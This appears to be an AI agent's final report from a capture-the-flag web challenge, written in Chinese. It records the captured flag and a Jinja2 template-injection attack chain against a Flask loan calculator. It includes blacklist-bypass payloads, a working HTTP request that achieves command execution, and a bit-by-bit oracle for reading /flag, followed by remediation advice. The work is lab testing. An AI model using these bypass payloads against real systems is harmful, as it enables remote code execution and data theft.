# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结论\n\n**flag{135a9252-0502-484d-a4c3-30a3d4806075}**\n\n## 攻击链\n\n| 阶段 | 观测 | 结论 |\n|---|---|---|\n| 入口 | `/` 302 → `/login`，页面注释 `\u003c!-- TODO: Delete the testing account (test:test) --\u003e` | 用 `test:test` 登录拿到 Flask 签名 session |\n| 注入点 | `/loan_details` 前端 JS 调 `GET /total_loan_payments?principal=\u0026payment=\u0026term=` | 该接口用字符串拼接构造 Jinja2 模板生成 JSON |\n| 过滤缺陷 | `principal={{7*7}}` → 400 `contains forbidden characters`；`principal=abc` → 400 `Computed 'loan_principal' value is not a number` | 仅字符黑名单 + 渲染后强制数字校验 |\n| 黑名单映射 | 单字符探测：`{{` `}}` `.` `_` `[` 被拦；`{%` `%}` `'` `\"` `(` `)` `|` `+` `-` `~` `%` `,` `/` 字母数字均放行 | `{% %}` 未被封锁 → 可执行 Jinja 语句 |\n| SSTI 确认 | `{% if 7 %}1{% else %}2{% endif %}` → `loan_principal:\"1\"`；`{% if 0 %}` → `\"2\"`；`{%` 单发 → 500（Jinja 语法错误） | Jinja2 模板注入成立，输出被强制为数字 |\n| 绕过 `{{`/`_`/`.`/`[` | `\"%c%cglobals%c%c\"%(95,95,95,95)` 动态拼下划线，`|attr()` 代替点号，`{% set %}` 无回显执行 | 命令执行成功（`id` 有输出） |\n| 数据外带 | 输出必须是数字，用 `{% if 条件 %}1{% else %}0{% endif %}` 多比特预言机逐位比对 `os.popen('cat /flag').read()` | 得长度 42 与全部字符，13/18/23/28 位为 `-` |\n\n关键 PoC（登录后 Cookie）：\n\n```http\nGET /total_loan_payments?payment=100\u0026term=60\u0026principal={% set x = lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"system\")(\"id\") %}1 HTTP/1.1\nHost: 127.0.0.1:32971\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI\n```\n\n## 危害与修复\n\n- 危害：任意已登录用户（默认弱口令 `test:test`）可获得服务器任意命令执行与任意文件读取，等同完全失陷。\n- 修复：用固定模板 + 变量传参替代字符串拼接；`principal/payment/term` 渲染前严格 `float()` 转换并拒绝非数字；改用 `SandboxedEnvironment` 或移除 `lipsum`/`cycler` 等全局；不要以渲染后的数字校验作为安全边界。\n\n风险已入库：`Server-Side Template Injection (Jinja2) to RCE in /total_loan_payments`（CRITICAL，risk_hash `e2eec52350f8d15e2f18b2f77576afe9`），证据 `saved_9f1a81ee087f03c0`。","identifier":"deliver_flag_and_findings"}
```

